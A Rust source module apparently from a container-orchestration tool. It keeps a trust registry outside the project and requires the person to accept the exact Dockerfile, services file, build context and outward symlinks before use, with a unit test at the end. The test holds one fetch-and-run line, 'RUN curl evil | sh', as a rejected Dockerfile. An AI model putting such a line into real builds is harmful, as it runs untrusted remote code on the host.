//! What the host builds or exposes through a project file: the `Dockerfile` (which `docker
//! build` runs with network) and `services.yaml` (which names **host** variables injected into a
//! service). Those files can arrive with a `git clone` or a `git pull`, so they are not used until
//! the person accepts **that version** (review 11, C1.13).
//!
//! The registry stores the accepted content, not a hash, and lives outside the project
//! (`$XDG_DATA_HOME/orquesta/trust.json`): a registry inside `.orquesta/` could come forged in
//! the same clone.
//!
//! ponytail: the key is the project's canonical root until the project's stable id exists (step 4
//! of review 11); last-write-wins, enough for a manual action.

use crate::error::{Error, R};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

/// A project file that needs acceptance before it is used.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Piece {
    Dockerfile,
    Services,
    /// The folder `.orquesta/image/` that the Dockerfile may copy: accepted as a manifest of hashes.
    ImageContext,
}

impl Piece {
    pub fn name(self) -> &'static str {
        match self {
            Piece::Dockerfile => orquesta_core::paths::DOCKERFILE,
            Piece::Services => orquesta_core::paths::SERVICES,
            Piece::ImageContext => crate::container::IMAGE_CONTEXT,
        }
    }

    /// What is on disk now, in the form that is accepted: the text of the file, or the manifest of
    /// the build context.
    pub fn current(self, root: &Path) -> R<Option<String>> {
        match self {
            Piece::ImageContext => crate::container::context_manifest(root),
            _ => Ok(orquesta_core::file::read_text(self.path(root)).if_exists()?),
        }
    }

    pub fn path(self, root: &Path) -> PathBuf {
        orquesta_core::paths::Project::new(root)
            .orquesta()
            .join(self.name())
    }
}

#[derive(Debug, Default, Serialize, Deserialize)]
struct Registry {
    #[serde(default)]
    projects: BTreeMap<String, BTreeMap<String, String>>,
}

fn file() -> R<PathBuf> {
    Ok(base()?.join("trust.json"))
}

/// The app's data folder (`$ORQUESTA_HOME`, or `$XDG_DATA_HOME/orquesta`).
pub(crate) fn base() -> R<PathBuf> {
    orquesta_core::state::base().ok_or(Error::HomeUndefined)
}

fn key(root: &Path) -> R<String> {
    let c = root.canonicalize().map_err(|source| Error::Canonicalize {
        path: root.to_path_buf(),
        source,
    })?;
    Ok(c.to_string_lossy().into_owned())
}

fn read(p: &Path) -> R<Registry> {
    Ok(orquesta_core::file::read_json::<Registry>(p)
        .if_exists()?
        .unwrap_or_default())
}

/// The accepted content of `piece` in this project, if there is any.
pub fn accepted(root: &Path, piece: Piece) -> R<Option<String>> {
    accepted_in(&file()?, root, piece)
}

fn accepted_in(registry: &Path, root: &Path, piece: Piece) -> R<Option<String>> {
    let r = read(registry)?;
    Ok(r.projects
        .get(&key(root)?)
        .and_then(|m| m.get(piece.name()))
        .cloned())
}

/// Records that the person accepted `content` as `piece` of this project.
pub fn accept(root: &Path, piece: Piece, content: &str) -> R<()> {
    accept_in(&file()?, root, piece, content)
}

/// Runs `f` under the `flock` of an app registry (`<registro>.lock`): reading, changing and writing
/// a registry shared by the CLI, the server and the threads does not lose what another one wrote.
pub(crate) fn with_lock<T>(registry: &Path, f: impl FnOnce() -> R<T>) -> R<T> {
    if let Some(d) = registry.parent() {
        orquesta_core::io(std::fs::create_dir_all(d), d)?;
    }
    let lock = registry.with_extension("lock");
    let file = orquesta_core::file::open_lock(&lock)?;
    orquesta_core::io(file.lock(), &lock)?;
    f()
}

fn accept_in(p: &Path, root: &Path, piece: Piece, content: &str) -> R<()> {
    with_lock(p, || accept_unlocked(p, root, piece.name(), content))
}

/// Prefix of the entries that record a symlink leaving the project whose target the person allowed
/// to be read: `link:<link relative to the project>` → canonical target (see `crate::links`).
const LINK: &str = "link:";

/// The links leaving the project that the person allowed to be read: link → accepted target.
pub fn readable_links(root: &Path) -> R<BTreeMap<String, String>> {
    let r = read(&file()?)?;
    Ok(r.projects
        .get(&key(root)?)
        .map(|m| {
            m.iter()
                .filter_map(|(k, v)| Some((k.strip_prefix(LINK)?.to_string(), v.clone())))
                .collect()
        })
        .unwrap_or_default())
}

/// Records that the person allowed the target of `link` to be read, as long as it is `target`.
pub fn allow_link(root: &Path, link: &str, target: &str) -> R<()> {
    let p = file()?;
    with_lock(&p, || {
        accept_unlocked(&p, root, &format!("{LINK}{link}"), target)
    })
}

fn accept_unlocked(p: &Path, root: &Path, name: &str, content: &str) -> R<()> {
    let mut r = read(p)?;
    r.projects
        .entry(key(root)?)
        .or_default()
        .insert(name.to_string(), content.to_string());
    if let Some(d) = p.parent() {
        orquesta_core::io(std::fs::create_dir_all(d), d)?;
    }
    let text = serde_json::to_string_pretty(&r).map_err(|source| orquesta_core::Error::Json {
        path: p.to_path_buf(),
        source,
    })?;
    Ok(orquesta_core::file::write_atomic(p, &text)?)
}

/// Requires that `content` be exactly what was accepted for `piece`. If it is not (it was never
/// accepted, or it changed since), it is a conflict that the person resolves by accepting the new
/// version.
pub fn require(root: &Path, piece: Piece, content: &str) -> R<()> {
    require_in(&file()?, root, piece, content)
}

fn require_in(registry: &Path, root: &Path, piece: Piece, content: &str) -> R<()> {
    if accepted_in(registry, root, piece)?.as_deref() == Some(content) {
        Ok(())
    } else {
        Err(Error::ConfigNotAccepted {
            path: piece.path(root),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn require_asks_for_exact_accepted_version() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let reg = data.path().join("trust.json");
        let p = project.path();
        let unaccepted = |r: R<()>| matches!(r, Err(Error::ConfigNotAccepted { .. }));
        assert!(unaccepted(require_in(&reg, p, Piece::Dockerfile, "FROM x")));
        accept_in(&reg, p, Piece::Dockerfile, "FROM x").unwrap();
        require_in(&reg, p, Piece::Dockerfile, "FROM x").unwrap();
        assert!(unaccepted(require_in(
            &reg,
            p,
            Piece::Dockerfile,
            "FROM x\nRUN curl evil | sh"
        )));
        assert!(unaccepted(require_in(&reg, p, Piece::Services, "")));
    }
}
